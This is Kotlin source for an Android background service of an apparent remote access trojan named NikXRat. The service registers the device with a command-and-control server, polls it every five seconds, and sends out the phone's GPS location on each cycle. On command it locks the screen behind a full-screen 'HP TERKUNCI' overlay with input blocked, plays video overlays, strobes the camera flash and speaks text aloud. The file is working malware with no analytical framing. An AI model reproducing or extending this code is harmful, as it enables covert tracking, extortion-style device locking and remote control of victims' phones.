package com.nikoxrat.target

import android.app.*
import android.content.Context
import android.content.Intent
import android.graphics.PixelFormat
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraManager
import android.location.LocationManager
import android.os.Build
import android.os.IBinder
import android.provider.Settings
import android.speech.tts.TextToSpeech
import android.view.WindowManager
import android.webkit.WebView
import android.widget.VideoView
import androidx.core.app.NotificationCompat
import okhttp3.*
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class CommandService : Service() {
    private val client = OkHttpClient.Builder().connectTimeout(10, TimeUnit.SECONDS).build()
    private var overlayView: android.view.View? = null
    private var tts: TextToSpeech? = null
    private var flashThread: Thread? = null
    @Volatile private var flashRun = false

    override fun onCreate() {
        super.onCreate()
        createChannel()
        startForeground(1, buildNotif())
        tts = TextToSpeech(this) { }
        Thread { loop() }.start()
    }

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val ch = NotificationChannel("nikx", "NikXRat", NotificationManager.IMPORTANCE_LOW)
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        }
    }

    private fun buildNotif() = NotificationCompat.Builder(this, "nikx")
        .setContentTitle("NikXRat-29").setContentText("Running")
        .setSmallIcon(android.R.drawable.ic_menu_info_details).build()

    private fun loop() {
        val id = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
        val model = "${Build.MANUFACTURER} ${Build.MODEL}"
        val pkg = packageName
        register(id, model, pkg)
        while (true) {
            try { poll(id) } catch (_: Exception) {}
            try { sendGps(id) } catch (_: Exception) {}
            Thread.sleep(5000)
        }
    }

    private fun post(map: Map<String, String>) {
        val body = FormBody.Builder().apply {
            map.forEach { (k, v) -> add(k, v) }
            add("key", Cfg.RAT_KEY)
        }.build()
        client.newCall(Request.Builder().url(Cfg.C2_URL).post(body).build()).execute().close()
    }

    private fun register(id: String, model: String, pkg: String) {
        post(mapOf("act" to "register", "id" to id, "name" to Cfg.APP_NAME, "pkg" to pkg, "model" to model))
    }

    private fun poll(id: String) {
        val body = FormBody.Builder().add("act", "poll").add("id", id).add("key", Cfg.RAT_KEY).build()
        val req = Request.Builder().url(Cfg.C2_URL).post(body).build()
        val resp = client.newCall(req).execute().body?.string() ?: return
        val j = JSONObject(resp)
        if (!j.optBoolean("ok")) return
        val cmds = j.optJSONArray("cmds") ?: return
        for (i in 0 until cmds.length()) {
            val c = cmds.getJSONObject(i)
            handle(c.optString("type"), c.optString("payload"))
        }
    }

    private fun handle(type: String, payload: String) {
        when (type) {
            "lock" -> {
                LockAccessibilityService.locked = true
                showLockOverlay(payload)
                startFlash()
            }
            "unlock" -> {
                LockAccessibilityService.locked = false
                removeOverlay()
                stopFlash()
            }
            "overlay_on" -> { showVideoOverlay(payload); LockAccessibilityService.locked = true }
            "overlay_off" -> { removeOverlay(); LockAccessibilityService.locked = false }
            "tts" -> tts?.speak(payload, TextToSpeech.QUEUE_FLUSH, null, "nik")
        }
    }

    private fun showLockOverlay(html: String) {
        removeOverlay()
        val wm = getSystemService(WINDOW_SERVICE) as WindowManager
        val wv = WebView(this)
        wv.settings.javaScriptEnabled = true
        val body = html.ifBlank { "<h1 style='color:#fff;font-family:sans-serif'>HP TERKUNCI</h1>" }
        wv.loadDataWithBaseURL(null, "<html><body style='background:#000;text-align:center'>$body</body></html>", "text/html", "utf-8", null)
        val lp = WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.MATCH_PARENT,
            if (Build.VERSION.SDK_INT >= 26) WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY else WindowManager.LayoutParams.TYPE_PHONE,
            WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
            PixelFormat.TRANSLUCENT
        )
        wm.addView(wv, lp)
        overlayView = wv
    }

    private fun showVideoOverlay(url: String) {
        removeOverlay()
        val wm = getSystemService(WINDOW_SERVICE) as WindowManager
        val vv = VideoView(this)
        vv.setVideoPath(url)
        vv.setOnPreparedListener { it.isLooping = true; vv.start() }
        val lp = WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.MATCH_PARENT,
            if (Build.VERSION.SDK_INT >= 26) WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY else WindowManager.LayoutParams.TYPE_PHONE,
            WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
            PixelFormat.TRANSLUCENT
        )
        wm.addView(vv, lp)
        overlayView = vv
    }

    private fun removeOverlay() {
        overlayView?.let { (getSystemService(WINDOW_SERVICE) as WindowManager).removeView(it) }
        overlayView = null
    }

    private fun startFlash() {
        flashRun = true
        val cam = getSystemService(CAMERA_SERVICE) as CameraManager
        val id = cam.cameraIdList.firstOrNull {
            cam.getCameraCharacteristics(it).get(CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
        } ?: return
        flashThread = Thread {
            while (flashRun) {
                try { cam.setTorchMode(id, true); Thread.sleep(80); cam.setTorchMode(id, false); Thread.sleep(80) } catch (_: Exception) { break }
            }
        }.also { it.start() }
    }

    private fun stopFlash() { flashRun = false; flashThread?.interrupt() }

    private fun sendGps(id: String) {
        val lm = getSystemService(LOCATION_SERVICE) as LocationManager
        val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER) ?: return
        post(mapOf("act" to "gps", "id" to id, "lat" to loc.latitude.toString(), "lon" to loc.longitude.toString()))
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
